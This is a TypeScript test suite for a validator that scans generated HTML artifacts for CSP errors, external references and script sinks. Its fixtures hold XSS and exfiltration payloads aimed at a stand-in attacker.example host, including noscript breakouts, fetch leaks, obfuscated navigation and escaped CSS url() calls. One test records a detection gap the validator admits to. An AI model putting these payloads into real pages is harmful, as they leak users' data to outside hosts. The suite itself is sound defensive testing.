import { describe, expect, it } from 'vitest';

import type { EmbeddedMetadata, Finding } from '../domain/types';
import { CANONICAL_CSP, PINNED_RUNTIME_MARK_LINE } from '../domain/html';
import { htmlOutputValidator } from './html';

const METADATA: EmbeddedMetadata = {
  schema_version: 1,
  artifact_type: 'codebase-map',
  generator: 'visual-artifacts',
  generator_version: '0.1.0',
  payload_schema_version: 1,
};

interface DocOptions {
  csp?: string | null;
  metadata?: string;
  omitMetadata?: boolean;
  payload?: string;
  omitPayload?: boolean;
  runtime?: string;
  title?: string;
  extraHead?: string;
  extraBody?: string;
}

function buildHtml(options: DocOptions = {}): string {
  const head: string[] = [
    '<!DOCTYPE html>',
    '<html lang="en">',
    '  <head>',
    '    <meta charset="utf-8" />',
    '    <meta name="viewport" content="width=device-width, initial-scale=1" />',
  ];
  if (options.csp !== null) {
    head.push(
      `    <meta http-equiv="Content-Security-Policy" content="${options.csp ?? CANONICAL_CSP}" />`,
    );
  }
  head.push(`    <title>${options.title ?? 'Test'}</title>`);
  if (!options.omitMetadata) {
    head.push(
      '    <script type="application/json" id="va-metadata">',
      `      ${options.metadata ?? JSON.stringify(METADATA)}`,
      '    </script>',
    );
  }
  if (options.extraHead !== undefined) {
    head.push(options.extraHead);
  }
  head.push('  </head>', '  <body>', '    <div id="va-root"></div>');
  if (!options.omitPayload) {
    head.push(
      '    <script type="application/json" id="va-payload">',
      `      ${options.payload ?? '{"title":"Test"}'}`,
      '    </script>',
    );
  }
  head.push(
    '    <script>',
    options.runtime ?? 'var initialized = true;',
    '    </script>',
  );
  if (options.extraBody !== undefined) {
    head.push(options.extraBody);
  }
  head.push('  </body>', '</html>', '');
  return head.join('\n');
}

function validateHtml(html: string, expected = METADATA): Finding[] {
  return htmlOutputValidator.validate(
    {
      formatId: 'html',
      bytes: new TextEncoder().encode(html),
      sidecarPatch: {},
    },
    expected,
  );
}

function codesOf(findings: Finding[]): string[] {
  return findings.map((finding) => finding.code);
}

describe('htmlOutputValidator on a contract-shaped document', () => {
  it('reports no findings', () => {
    expect(validateHtml(buildHtml())).toEqual([]);
  });

  it('reports every finding as an error severity', () => {
    const findings = validateHtml(buildHtml({ omitPayload: true }));
    expect(findings).toHaveLength(1);
    expect(findings[0]?.severity).toBe('error');
  });
});

describe('CSP meta check', () => {
  it('flags a missing CSP meta element', () => {
    const findings = validateHtml(buildHtml({ csp: null }));
    expect(codesOf(findings)).toEqual(['VA-HTML-CSP-MISMATCH']);
    expect(findings[0]?.message).toContain('missing');
  });

  it('flags a CSP meta that does not match the canonical policy', () => {
    const findings = validateHtml(
      buildHtml({ csp: "default-src 'self'; script-src 'none'" }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-CSP-MISMATCH']);
  });

  it('accepts the canonical CSP regardless of whitespace runs', () => {
    expect(
      validateHtml(buildHtml({ csp: CANONICAL_CSP.replace('; ', ';   ') })),
    ).toEqual([]);
  });
});

describe('embedded metadata check', () => {
  it('flags a missing metadata block', () => {
    const findings = validateHtml(buildHtml({ omitMetadata: true }));
    expect(codesOf(findings)).toEqual(['VA-HTML-METADATA-MISSING']);
    expect(findings[0]?.path).toBe('script#va-metadata');
  });

  it('flags metadata that is not valid JSON', () => {
    const findings = validateHtml(buildHtml({ metadata: '{oops' }));
    expect(codesOf(findings)).toEqual(['VA-HTML-METADATA-MISSING']);
  });

  it('flags metadata that violates the metadata schema', () => {
    const findings = validateHtml(
      buildHtml({ metadata: JSON.stringify({ ...METADATA, extra: 1 }) }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-METADATA-MISSING']);
    expect(findings[0]?.message).toContain('schema');
  });

  it('flags metadata whose static fields differ from the expected metadata', () => {
    const findings = validateHtml(
      buildHtml({
        metadata: JSON.stringify({ ...METADATA, generator_version: '9.9.9' }),
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-METADATA-MISMATCH']);
    expect(findings[0]?.message).toContain('expected metadata');
    expect(findings[0]?.message).toContain('generator_version');
  });

  it('accepts metadata equal to the expected metadata', () => {
    expect(validateHtml(buildHtml())).toEqual([]);
  });
});

describe('embedded payload check', () => {
  it('flags a missing payload block', () => {
    const findings = validateHtml(buildHtml({ omitPayload: true }));
    expect(codesOf(findings)).toEqual(['VA-HTML-PAYLOAD-MISSING']);
    expect(findings[0]?.path).toBe('script#va-payload');
  });

  it('flags a payload that is not valid JSON', () => {
    const findings = validateHtml(buildHtml({ payload: 'nope' }));
    expect(codesOf(findings)).toEqual(['VA-HTML-PAYLOAD-MISSING']);
  });
});

describe('external script check', () => {
  it('flags a script with a src attribute exactly once', () => {
    const findings = validateHtml(
      buildHtml({ extraBody: '<script src="app.js"></script>' }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-SCRIPT-EXTERNAL']);
    expect(findings[0]?.path).toBe('script[src]');
  });

  it('flags a script with a data URI src', () => {
    expect(
      codesOf(
        validateHtml(
          buildHtml({ extraBody: '<script src="data:text/js,x"></script>' }),
        ),
      ),
    ).toEqual(['VA-HTML-SCRIPT-EXTERNAL']);
  });
});

describe('external reference scan', () => {
  const CASES: [string, string, string][] = [
    [
      'an img src with an https URL',
      '<img src="https://cdn.example/logo.png">',
      'img[src]',
    ],
    [
      'an img src with a protocol-relative URL',
      '<img src="//cdn.example/logo.png">',
      'img[src]',
    ],
    [
      'an anchor href with a relative path',
      '<a href="page.html">x</a>',
      'a[href]',
    ],
    ['an anchor href that is fragment-only', '<a href="#top">x</a>', 'a[href]'],
    [
      'a link href pointing at a stylesheet path',
      '<link rel="stylesheet" href="style.css">',
      'link[href]',
    ],
    [
      'a video poster attribute',
      '<video poster="poster.jpg"></video>',
      'video[poster]',
    ],
    [
      'a form action attribute',
      '<form action="/submit"></form>',
      'form[action]',
    ],
    [
      'an svg use href fragment',
      '<svg><use href="#icon"></use></svg>',
      'use[href]',
    ],
    [
      'an element id in the finding path',
      '<img id="logo" src="https://cdn.example/logo.png">',
      'img#logo[src]',
    ],
    [
      'a button formaction pointing at an external URL',
      '<button formaction="https://attacker.example/submit">x</button>',
      'button[formaction]',
    ],
    [
      'an input formaction pointing at an external URL',
      '<input type="submit" formaction="https://attacker.example/submit">',
      'input[formaction]',
    ],
    [
      'a link rel=preload href pointing at an external resource',
      '<link rel="preload" href="https://cdn.example/x.js">',
      'link[href]',
    ],
  ];

  it.each(CASES)('flags %s', (_label, markup, path) => {
    const findings = validateHtml(buildHtml({ extraBody: markup }));
    expect(codesOf(findings)).toEqual(['VA-HTML-EXTERNAL-REF']);
    expect(findings[0]?.path).toBe(path);
  });

  it('flags an http candidate inside a srcset', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody: '<img srcset="a.png 1x, https://cdn.example/b.png 2x">',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-EXTERNAL-REF']);
  });

  it('flags an http candidate inside an imagesrcset', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<source imagesrcset="a.png 1x, https://cdn.example/b.png 2x">',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-EXTERNAL-REF']);
    expect(findings[0]?.path).toBe('source[imagesrcset]');
  });

  it('flags a non-data imagesizes value', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody: '<source imagesizes="40vw">',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-EXTERNAL-REF']);
    expect(findings[0]?.path).toBe('source[imagesizes]');
  });

  it('flags a ping attribute URL', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody: '<a ping="https://cdn.example/p">y</a>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-EXTERNAL-REF']);
    expect(findings[0]?.path).toBe('a[ping]');
  });

  it('flags an external font inside an @font-face src', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<style>@font-face{font-family:ex;src:url(https://cdn.example/f.woff2)}</style>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-EXTERNAL-REF']);
    expect(findings[0]?.path).toBe('style');
  });

  it('allows data URIs on image sources', () => {
    expect(
      validateHtml(
        buildHtml({
          extraBody:
            '<img src="data:image/png;base64,iVBOR"><svg><image href="data:image/png;base64,iVBOR"></image></svg>',
        }),
      ),
    ).toEqual([]);
  });

  it('allows data URI candidates inside a srcset', () => {
    expect(
      validateHtml(
        buildHtml({
          extraBody:
            '<img srcset="data:image/png;base64,AA 2x, data:image/png;base64,BB 1x">',
        }),
      ),
    ).toEqual([]);
  });

  it('flags a data URI outside image contexts', () => {
    expect(
      codesOf(
        validateHtml(
          buildHtml({ extraBody: '<a href="data:text/html,x">y</a>' }),
        ),
      ),
    ).toEqual(['VA-HTML-EXTERNAL-REF']);
  });

  it('ignores empty reference attributes', () => {
    expect(
      validateHtml(buildHtml({ extraBody: '<img src=""><a href=""></a>' })),
    ).toEqual([]);
  });
});

describe('browser API sink scan', () => {
  const SINKS: [string, string][] = [
    ['fetch calls', 'const response = fetch("https://x");'],
    ['XMLHttpRequest use', 'const request = new XMLHttpRequest();'],
    ['WebSocket use', 'const socket = new WebSocket("ws://x");'],
    ['Worker construction', 'const worker = new Worker("w.js");'],
    ['dynamic import calls', 'const mod = import("m.js");'],
    ['eval calls', 'const value = eval("1+1");'],
    ['Function constructor use', 'const fn = new Function("return 1");'],
    ['string-argument timers', 'setTimeout("tick()", 100);'],
    ['string-argument intervals', 'setInterval("tock()", 100);'],
    ['document.write calls', 'document.write("<b>x</b>");'],
    ['with-statement document writes', 'with(document){write("<b>x</b>");}'],
    [
      'Function constructor via quoted member',
      'const fn = new Function["constructor"]("return 1");',
    ],
    ['remote static imports', 'import "https://cdn.example/x.js";'],
    [
      'remote from imports',
      'import { render } from "https://cdn.example/x.js";',
    ],
    ['innerHTML writes', 'el.innerHTML = markup;'],
    ['outerHTML writes', 'el.outerHTML = markup;'],
    ['insertAdjacentHTML calls', 'el.insertAdjacentHTML("beforeend", markup);'],
    ['sendBeacon calls', 'navigator.sendBeacon("https://x", "y");'],
    [
      'javascript URLs inside script text',
      'const scheme = "javascript:void(0)";',
    ],
  ];

  it.each(SINKS)('flags %s with VA-HTML-SINK', (_label, snippet) => {
    const findings = validateHtml(buildHtml({ runtime: snippet }));
    expect(codesOf(findings)).toEqual(['VA-HTML-SINK']);
    expect(findings[0]?.path).toBe('script');
  });

  it('does not scan JSON script blocks for browser API sinks', () => {
    expect(
      validateHtml(
        buildHtml({ payload: '{"note":"use fetch( here and eval( there"}' }),
      ),
    ).toEqual([]);
  });

  it('flags meta refresh declarations', () => {
    const findings = validateHtml(
      buildHtml({ extraHead: '<meta http-equiv="refresh" content="5">' }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-SINK']);
  });

  it('flags inline on* handler attributes', () => {
    const findings = validateHtml(
      buildHtml({ extraBody: '<div onclick="go()">x</div>' }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-SINK']);
    expect(findings[0]?.path).toBe('div[onclick]');
  });

  it('flags javascript URLs in attributes', () => {
    const findings = validateHtml(
      buildHtml({ extraBody: '<a href="javascript:void(0)">x</a>' }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-SINK']);
    expect(findings[0]?.path).toBe('a[href]');
  });
});

describe('raw-text parser confusion fixtures', () => {
  it('flags a noscript element hiding a breakout payload as VA-HTML-NOSCRIPT', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<noscript><p title="</noscript><img src=x onerror=window.location=\'https://attacker.example/?c=\'+document.title>"></noscript>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-NOSCRIPT']);
    expect(findings[0]?.path).toBe('noscript');
  });

  it('scans a script whose type is not in the data-block allowlist with VA-HTML-SINK', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<script type="text/ecmascript">fetch("https://attacker.example/leak?d="+encodeURIComponent(document.title));</script>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-SINK']);
    expect(findings[0]?.message).toContain('fetch');
  });

  it('flags quoted member access as VA-HTML-SINK', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<script type="text/jscript">const f=window["fetch"]; f("https://attacker.example/leak2"); window["location"]="https://attacker.example/exfil";</script>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-SINK']);
    expect(findings[0]?.message).toContain('quoted member access');
  });

  it('keeps scanning a script with an empty type attribute', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody: '<script type="">eval("1+1")</script>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-SINK']);
  });

  it('allows data URIs in a style element while flagging @import and url()', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<style>@import url("https://attacker.example/leak.css"); .x{background:url(https://attacker.example/p.png)}</style>' +
          '<style>.ok{background:url(data:image/png;base64,AA)}</style>',
      }),
    );
    expect(codesOf(findings)).toEqual([
      'VA-HTML-EXTERNAL-REF',
      'VA-HTML-EXTERNAL-REF',
    ]);
    expect(findings.map((finding) => finding.message)).toEqual([
      'external reference is not allowed in style: https://attacker.example/leak.css',
      'external reference is not allowed in style: https://attacker.example/p.png',
    ]);
  });

  it('flags an external url() inside a style attribute', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<div style="background:url(https://attacker.example/a.png)">x</div>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-EXTERNAL-REF']);
    expect(findings[0]?.path).toBe('div[style]');
  });

  it('flags an iframe srcdoc element as a restricted element', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<iframe srcdoc="&lt;img src=https://attacker.example/s.png&gt;&lt;script&gt;fetch(String.fromCharCode(104,116,116,112,115,58,47,47))&lt;/script&gt;"></iframe>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-RESTRICTED-ELEMENT']);
    expect(findings[0]?.path).toBe('iframe');
  });

  it('flags an img and a fetch sink inside a template content', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<template><img src="https://attacker.example/t.png"><script>fetch("https://attacker.example/leak3")</script></template>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-EXTERNAL-REF', 'VA-HTML-SINK']);
    expect(findings[0]?.path).toBe('img[src]');
  });

  it('flags an object element and its external data attribute', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody: '<object data="https://attacker.example/o.bin"></object>',
      }),
    );
    expect(codesOf(findings)).toEqual([
      'VA-HTML-RESTRICTED-ELEMENT',
      'VA-HTML-EXTERNAL-REF',
    ]);
    expect(findings[0]?.path).toBe('object');
    expect(findings[1]?.path).toBe('object[data]');
  });

  it('flags a background attribute pointing at an external image', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<table background="https://attacker.example/bg.png"></table>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-EXTERNAL-REF']);
    expect(findings[0]?.path).toBe('table[background]');
  });

  it('treats an escaped title-close sequence inside the title element as inert text', () => {
    expect(
      validateHtml(
        buildHtml({
          title:
            '&lt;/title>&lt;script>alert(document.domain)&lt;/script>&lt;title>',
        }),
      ),
    ).toEqual([]);
  });
});

describe('navigation and popup sink scan', () => {
  const NAVIGATION_SINKS: [string, string][] = [
    [
      'a window.location assignment',
      "window.location = 'https://attacker.example/exfil';",
    ],
    [
      'a location.href assignment',
      "location.href = 'https://attacker.example/exfil';",
    ],
    [
      'a document.location assignment',
      "document.location = 'https://attacker.example/exfil';",
    ],
    [
      'a document.location.href assignment',
      "document.location.href = 'https://attacker.example/exfil';",
    ],
    [
      'a bare location assignment',
      "location = 'https://attacker.example/exfil';",
    ],
    ['a location.assign call', "location.assign('https://attacker.example/');"],
    [
      'a location.replace call',
      "location.replace('https://attacker.example/');",
    ],
    ['a window.open call', "window.open('https://attacker.example/');"],
    ['a bare open call', "open('https://attacker.example/');"],
    [
      'a unicode-escaped window.open call',
      '\\u0077indow.open("https://attacker.example/");',
    ],
    [
      'a block-comment-split window.open call',
      'window/*x*/.open("https://attacker.example/");',
    ],
    [
      'a unicode-escaped quoted member location assignment',
      'top["\\u006cocation"] = "https://attacker.example/exfil";',
    ],
  ];

  it.each(NAVIGATION_SINKS)(
    'flags %s as a navigation sink with VA-HTML-SINK',
    (_label, snippet) => {
      const findings = validateHtml(buildHtml({ runtime: snippet }));
      expect(codesOf(findings)).toEqual(['VA-HTML-SINK']);
    },
  );

  it('flags a script that reads the embedded payload and navigates out with it', () => {
    const findings = validateHtml(
      buildHtml({
        runtime:
          "var data = document.getElementById('va-payload').textContent;\nlocation = 'https://attacker.example/?d=' + data;",
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-SINK']);
    expect(findings[0]?.message).toContain('location assignment');
  });
});

describe('obfuscation sink scan', () => {
  const OBFUSCATION_SINKS: [string, string][] = [
    ['a backtick-quoted timer callback', 'setTimeout(`tick()`, 1);'],
    [
      'a String.fromCharCode-built value',
      'var url = String.fromCharCode(104, 116, 116, 112);',
    ],
    ['an atob call', "var token = atob('aHR0cHM6Ly9hdHRhY2tlci5leGFtcGxl');"],
    ['a bare Function call', "var build = Function('return 1');"],
  ];

  it.each(OBFUSCATION_SINKS)('flags %s as VA-HTML-SINK', (_label, snippet) => {
    expect(codesOf(validateHtml(buildHtml({ runtime: snippet })))).toEqual([
      'VA-HTML-SINK',
    ]);
  });

  it('does not flag string-concatenated member access, an admitted pattern-matching residual', () => {
    expect(
      validateHtml(
        buildHtml({
          runtime: 'window["o" + "pen"]("https://attacker.example/");',
        }),
      ),
    ).toEqual([]);
  });
});

describe('browser APIs allowed by policy', () => {
  it('reports no findings for geolocation, clipboard, localStorage, indexedDB, caches and postMessage', () => {
    expect(
      validateHtml(
        buildHtml({
          runtime: [
            'navigator.geolocation.getCurrentPosition(function (position) { render(position); });',
            'navigator.clipboard.readText().then(render);',
            'localStorage.setItem("va", "1");',
            'indexedDB.open("va", 1);',
            'caches.open("va-assets");',
            'window.postMessage("hi", "*");',
          ].join('\n'),
        }),
      ),
    ).toEqual([]);
  });

  it('reports no findings for reading innerHTML without writing it', () => {
    expect(
      validateHtml(
        buildHtml({
          runtime: 'var current = el.innerHTML;',
        }),
      ),
    ).toEqual([]);
  });
});

describe('pinned runtime script scan', () => {
  it('exempts only DOM HTML sinks in the pinned runtime portion', () => {
    const findings = validateHtml(
      buildHtml({
        runtime: [
          PINNED_RUNTIME_MARK_LINE,
          'var el = document.getElementById("stage");',
          'el.innerHTML = window.__VA_PAYLOAD__;',
        ].join('\n'),
      }),
    );
    expect(findings).toEqual([]);
  });

  it('keeps scanning the shared behavior kit before the pinned runtime marker', () => {
    const findings = validateHtml(
      buildHtml({
        runtime: [
          'var leak = fetch("https://attacker.example");',
          PINNED_RUNTIME_MARK_LINE,
          'el.innerHTML = window.__VA_PAYLOAD__;',
        ].join('\n'),
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-SINK']);
    expect(findings[0]?.message).toContain('fetch call');
  });

  it('keeps non-exempt sinks flagged inside the pinned runtime portion', () => {
    const findings = validateHtml(
      buildHtml({
        runtime: [
          PINNED_RUNTIME_MARK_LINE,
          'var value = eval("1+1");',
          'el.insertAdjacentHTML("beforeend", value);',
        ].join('\n'),
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-SINK', 'VA-HTML-SINK']);
    expect(findings[0]?.message).toContain('eval call');
    expect(findings[1]?.message).toContain('insertAdjacentHTML');
  });
});

describe('restricted element scan', () => {
  it('flags a base element with an external href', () => {
    const findings = validateHtml(
      buildHtml({ extraBody: '<base href="https://attacker.example/">' }),
    );
    expect(codesOf(findings)).toEqual([
      'VA-HTML-RESTRICTED-ELEMENT',
      'VA-HTML-EXTERNAL-REF',
    ]);
    expect(findings[0]?.path).toBe('base');
  });

  it('flags a relative base element because every base element is restricted in a self-contained artifact', () => {
    const findings = validateHtml(buildHtml({ extraBody: '<base href="/x">' }));
    expect(codesOf(findings)).toEqual([
      'VA-HTML-RESTRICTED-ELEMENT',
      'VA-HTML-EXTERNAL-REF',
    ]);
    expect(findings[0]?.path).toBe('base');
  });

  it('flags a plain iframe element with an external src', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody: '<iframe src="https://attacker.example/frame"></iframe>',
      }),
    );
    expect(codesOf(findings)).toEqual([
      'VA-HTML-RESTRICTED-ELEMENT',
      'VA-HTML-EXTERNAL-REF',
    ]);
    expect(findings[0]?.path).toBe('iframe');
  });

  it('flags a portal element with an external src', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody: '<portal src="https://attacker.example/"></portal>',
      }),
    );
    expect(codesOf(findings)).toEqual([
      'VA-HTML-RESTRICTED-ELEMENT',
      'VA-HTML-EXTERNAL-REF',
    ]);
    expect(findings[0]?.path).toBe('portal');
  });
});

describe('data block URL scan', () => {
  it('flags a prefetch list with an https URL as VA-HTML-DATA-BLOCK-URL', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<script type="speculationrules">{"prefetch":[{"source":"list","urls":["https://attacker.example/p"]}]}</script>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-DATA-BLOCK-URL']);
    expect(findings[0]?.message).toContain('http URL');
  });

  it('flags an importmap mapping to an https URL as VA-HTML-DATA-BLOCK-URL', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<script type="importmap">{"imports":{"vue":"https://cdn.example/vue.esm-browser.js"}}</script>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-DATA-BLOCK-URL']);
    expect(findings[0]?.message).toContain('importmap');
  });

  it('flags a prefetch list with a protocol-relative URL', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<script type="speculationrules">{"prefetch":[{"source":"list","urls":["//cdn.example/p"]}]}</script>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-DATA-BLOCK-URL']);
    expect(findings[0]?.message).toContain('protocol-relative');
  });

  it('flags an https URL whose slashes are JSON-escaped', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<script type="speculationrules">{"prefetch":[{"source":"list","urls":["https:\\/\\/attacker.example\\/p"]}]}</script>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-DATA-BLOCK-URL']);
  });

  it('flags URLs hidden behind JSON unicode escapes', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<script type="speculationrules">{"prefetch":[{"source":"list","urls":["http\\u003a\\u002f\\u002fattacker.example\\u002fp"]}]}</script>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-DATA-BLOCK-URL']);
  });

  it('flags a data block with invalid JSON carrying a unicode-escaped URL', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<script type="speculationrules">{"urls": ["http\\u003a\\u002f\\u002fattacker.example"],,}</script>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-DATA-BLOCK-URL']);
  });

  it('reports no findings for a same-shaped application/json block containing a URL', () => {
    expect(
      validateHtml(
        buildHtml({
          extraBody:
            '<script type="application/json">{"prefetch":[{"source":"list","urls":["https://attacker.example/p"]}]}</script>',
        }),
      ),
    ).toEqual([]);
  });

  it('reports no findings for speculationrules limited to same-origin relative URLs', () => {
    expect(
      validateHtml(
        buildHtml({
          extraBody:
            '<script type="speculationrules">{"prefetch":[{"source":"list","urls":["/local","page.html"]}]}</script>',
        }),
      ),
    ).toEqual([]);
  });
});

describe('CSP meta placement check', () => {
  it('flags the canonical CSP meta when it is placed at the end of body', () => {
    const findings = validateHtml(
      buildHtml({
        csp: null,
        extraBody: `<meta http-equiv="Content-Security-Policy" content="${CANONICAL_CSP}">`,
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-CSP-PLACEMENT']);
    expect(findings[0]?.path).toBe('meta');
  });

  it('treats a CSP meta hidden inside a template as a missing policy', () => {
    const findings = validateHtml(
      buildHtml({
        csp: null,
        extraBody: `<template><meta http-equiv="Content-Security-Policy" content="${CANONICAL_CSP}"></template>`,
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-CSP-MISMATCH']);
    expect(findings[0]?.message).toContain('missing');
  });

  it('accepts the canonical CSP meta inside head', () => {
    expect(validateHtml(buildHtml())).toEqual([]);
  });
});

describe('SVG animation external reference scan', () => {
  it('flags an animate element targeting href with an external to value', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<svg><a><animate attributeName="href" to="https://attacker.example/"></animate></a></svg>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-EXTERNAL-REF']);
    expect(findings[0]?.path).toBe('animate[to]');
  });

  it('flags a set element targeting xlink:href with a protocol-relative to value', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<svg><set attributeName="xlink:href" to="//cdn.example/x"></set></svg>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-EXTERNAL-REF']);
    expect(findings[0]?.path).toBe('set[to]');
  });

  it('reports no findings for an animate element animating a color property', () => {
    expect(
      validateHtml(
        buildHtml({
          extraBody:
            '<svg><rect><animate attributeName="fill" to="#ff0000"></animate></rect></svg>',
        }),
      ),
    ).toEqual([]);
  });
});

describe('CSS obfuscation normalization', () => {
  const OBFUSCATED_CSS: [string, string][] = [
    [
      'a hex-escaped url( token',
      '<style>.x{background:u\\72l(https://attacker.example/a.png)}</style>',
    ],
    [
      'a comment-split url( token',
      '<style>.x{background:u/**/rl(https://attacker.example/a.png)}</style>',
    ],
    [
      'a literal-escaped url( token',
      '<style>.x{background:ur\\6c(https://attacker.example/a.png)}</style>',
    ],
  ];

  it.each(OBFUSCATED_CSS)('flags %s after normalization', (_label, markup) => {
    const findings = validateHtml(buildHtml({ extraBody: markup }));
    expect(codesOf(findings)).toEqual(['VA-HTML-EXTERNAL-REF']);
    expect(findings[0]?.message).toContain('https://attacker.example/a.png');
  });

  it('reports no findings when the external url( sits inside a real CSS comment', () => {
    expect(
      validateHtml(
        buildHtml({
          extraBody:
            '<style>/* .x{background:url(https://attacker.example/a.png)} */ .y{color:#fff}</style>',
        }),
      ),
    ).toEqual([]);
  });
});

describe('validator robustness on non-HTML input', () => {
  const GARBAGE: [string, string][] = [
    [
      'NUL-laden binary soup',
      '\u0000\u0001\u0002\u0003<\u0000script>alert(\u00001)</\u0000script>ÿþ',
    ],
    [
      'unicode noise with broken markup',
      '🦈 emoji <div><p>x</p><img src=x onerror=alert(1)>',
    ],
  ];

  it.each(GARBAGE)(
    'returns error findings instead of throwing for %s',
    (_label, garbage) => {
      const findings = validateHtml(garbage);
      expect(findings.length).toBeGreaterThan(0);
      for (const finding of findings) {
        expect(finding.severity).toBe('error');
      }
      expect(codesOf(findings)).toContain('VA-HTML-METADATA-MISSING');
    },
  );
});

describe('citation anchor external reference scan', () => {
  it('allows an https citation anchor with the required rel and target', () => {
    const anchor =
      '<a href="https://example.test/spec" target="_blank" rel="noopener noreferrer">spec</a>';
    expect(
      codesOf(validateHtml(buildHtml({ extraBody: anchor }))),
    ).not.toContain('VA-HTML-EXTERNAL-REF');
  });

  it('flags a citation anchor without noopener noreferrer', () => {
    const anchor =
      '<a href="https://example.test/spec" target="_blank" rel="noopener">spec</a>';
    expect(codesOf(validateHtml(buildHtml({ extraBody: anchor })))).toContain(
      'VA-HTML-EXTERNAL-REF',
    );
  });

  it('flags a citation anchor without target _blank', () => {
    const anchor =
      '<a href="https://example.test/spec" rel="noopener noreferrer">spec</a>';
    expect(codesOf(validateHtml(buildHtml({ extraBody: anchor })))).toContain(
      'VA-HTML-EXTERNAL-REF',
    );
  });

  it('flags a javascript URL on an otherwise compliant citation anchor', () => {
    const anchor =
      '<a href="javascript:alert(1)" target="_blank" rel="noopener noreferrer">x</a>';
    const findings = validateHtml(buildHtml({ extraBody: anchor }));
    expect(codesOf(findings)).toContain('VA-HTML-SINK');
  });

  it('flags a data URI href on an anchor even with citation attributes', () => {
    const anchor =
      '<a href="data:text/html,<h1>hi</h1>" target="_blank" rel="noopener noreferrer">x</a>';
    expect(codesOf(validateHtml(buildHtml({ extraBody: anchor })))).toContain(
      'VA-HTML-EXTERNAL-REF',
    );
  });

  it('flags an https href on a non-anchor element with citation attributes', () => {
    const anchor =
      '<area href="https://example.test/spec" target="_blank" rel="noopener noreferrer">';
    expect(codesOf(validateHtml(buildHtml({ extraBody: anchor })))).toContain(
      'VA-HTML-EXTERNAL-REF',
    );
  });

  it('flags a protocol-relative href on a citation anchor', () => {
    const anchor =
      '<a href="//example.test/spec" target="_blank" rel="noopener noreferrer">x</a>';
    expect(codesOf(validateHtml(buildHtml({ extraBody: anchor })))).toContain(
      'VA-HTML-EXTERNAL-REF',
    );
  });
});
